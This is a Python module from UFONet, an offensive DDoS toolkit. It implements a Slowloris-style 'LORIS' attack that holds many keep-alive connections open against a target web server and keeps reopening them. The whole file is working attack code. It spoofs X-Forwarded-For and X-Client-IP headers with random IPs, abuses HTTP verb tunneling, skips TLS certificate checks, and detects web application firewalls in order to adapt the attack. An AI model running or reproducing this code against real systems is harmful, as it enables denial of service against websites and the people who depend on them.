#!/usr/bin/env python3 
# -*- coding: utf-8 -*-"
"""
This file is part of the UFONet project, https://ufonet.03c8.net

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

You should have received a copy of the GNU General Public License along
with UFONet; if not, write to the Free Software Foundation, Inc., 51
Franklin St, Fifth Floor, Boston, MA  02110-1301  USA
"""
import socket, random, ssl, re
from urllib.parse import urlparse
from core._target import target_host_port
from core.mods._attack_common import AttackConfig, random_public_ip

# UFONet Slow HTTP requests (LORIS) + [AI] WAF Detection
def setupSocket(self, ip):
    method = random.choice(self.methods)
    ip, port = target_host_port(ip)
    cfg = getattr(self, 'config', None)
    if cfg is None:
        cfg = AttackConfig()
    self.user_agent = cfg.user_agent or random.choice(self.agents).strip()
    headers = {'Host': cfg.host or str(ip), 'User-Agent': str(self.user_agent), 'Connection': 'keep-alive', 'Cache-Control': 'no-cache'}
    if method == 'X-METHOD':
        headers['X-HTTP-Method'] = 'PUT' # "Verb Tunneling Abuse" -> [RFC2616]
    if cfg.xforw:
        headers['X-Forwarded-For'] = random_public_ip()
    if cfg.xclient:
        headers['X-Client-IP'] = random_public_ip()
    line = 'POST / HTTP/1.1\r\n' if method == 'X-METHOD' else method + ' / HTTP/1.1\r\n'
    http_req = line + ''.join(name + ': ' + value + '\r\n' for name, value in headers.items()) + '\r\n'
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(cfg.connect_timeout(10))
    sock.connect((ip, port))
    if port == 443:
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        sock = ctx.wrap_socket(sock, server_hostname=ip)
    sock.sendall(http_req.encode('utf-8'))
    resp = sock.recv(1280).split("\n".encode('utf-8'))
    for l in resp:
        if "Location:".encode('utf-8') in l:
            try:
                ip = re.findall(r'https?://(?:[-\w.]|(?:%[\da-fA-F]{2}))+', l)[0] # extract new redirect url
                try:
                    ip = socket.gethostbyname(ip)
                except Exception:
                   try:
                       import dns.resolver
                       r = dns.resolver.Resolver()
                       from core._dns_pool import random_resolvers; r.nameservers = random_resolvers(2)
                       url = urlparse(ip)
                       a = r.resolve(url.netloc, "A") # A record
                       for rd in a:
                           ip = str(rd)
                   except Exception:
                       pass
            except Exception:
                pass
        else:
            self.wafs_file = "core/txt/wafs.txt" # set source path to retrieve 'wafs'
            try:
                f = open(self.wafs_file)
                wafs = f.readlines()
                f.close()
            except Exception:
                wafs = "broken!"
            sep = "##"
            for w in wafs:
                if sep not in w:
                    continue
                w = w.split(sep)
                signature = w[0] # signature
                t = w[1] # vendor
                if signature in l.decode('utf-8'):
                    print("[Info] [AI] [Control] FIREWALL DETECTED!! -> [" , str(t.split("\n")[0]) , "]")
                    self.warn_flag = True
                    return None, ip
    return sock, ip

def tractor(self, ip, requests): 
    n=0
    cfg = getattr(self, 'config', None)
    if cfg is None:
        cfg = AttackConfig()
    try:
        for i in range(requests): 
            n=n+1
            try:
                sock, ip = setupSocket(self, ip)
                if sock:
                    self.sockets.append(sock)
                    print("[Info] [AI] [LORIS] Firing 'tractor beam' ["+str(n)+"] -> [CONNECTED!]")
            except Exception:
                print("[Error] [AI] [LORIS] Failed to engage with 'tractor beam' ["+str(n)+"]")
        while True: # try to abuse HTTP Headers
            cfg.pace()
            for sock in list(self.sockets):
                try: 
                    sock, ip = setupSocket(self, ip)
                except socket.error:
                    self.sockets.remove(sock)
            for i in range(requests - len(self.sockets)):
                print("[Info] [AI] [LORIS] Re-opening closed 'tractor beam' -> [RE-LINKED!]")
                sock, ip = setupSocket(self, ip)
                if sock:
                    self.sockets.append(sock)
    except Exception:
        if self.warn_flag == False:
            print("[Error] [AI] [LORIS] Failing to engage... -> Is still target online? -> [Checking!]")
        else:
            print("[Info] [AI] [LORIS] The attack may not be effective due to the presence of a [FIREWALL] that blocks persistent connections -> [ABORTING!]")

class LORIS(object):
    def __init__(self):
        self.warn_flag = False
        self.sockets = []
        self.config = None
        self.agents_file = 'core/txt/user-agents.txt' # set source path to retrieve user-agents
        self.agents = []
        f = open(self.agents_file)
        agents = f.readlines()
        f.close()
        for agent in agents:
            self.agents.append(agent)
        self.methods = ['GET', 'POST', 'X-METHOD'] # supported HTTP requests methods

    def attacking(self, target, requests, config=None):
        self.config = config if config is not None else AttackConfig()
        print("[Info] [AI] Slow HTTP requests (LORIS) is ready to fire: [" , requests, "tractor beams ]")
        try:
            ip = socket.gethostbyname(target)
        except Exception:
            try:
                import dns.resolver
                r = dns.resolver.Resolver()
                from core._dns_pool import random_resolvers; r.nameservers = random_resolvers(2)
                url = urlparse(target)
                a = r.resolve(url.netloc, "A") # A record
                for rd in a:
                    ip = str(rd)
            except Exception:
                ip = target
        tractor(self, ip, requests) # attack with LORIS using threading
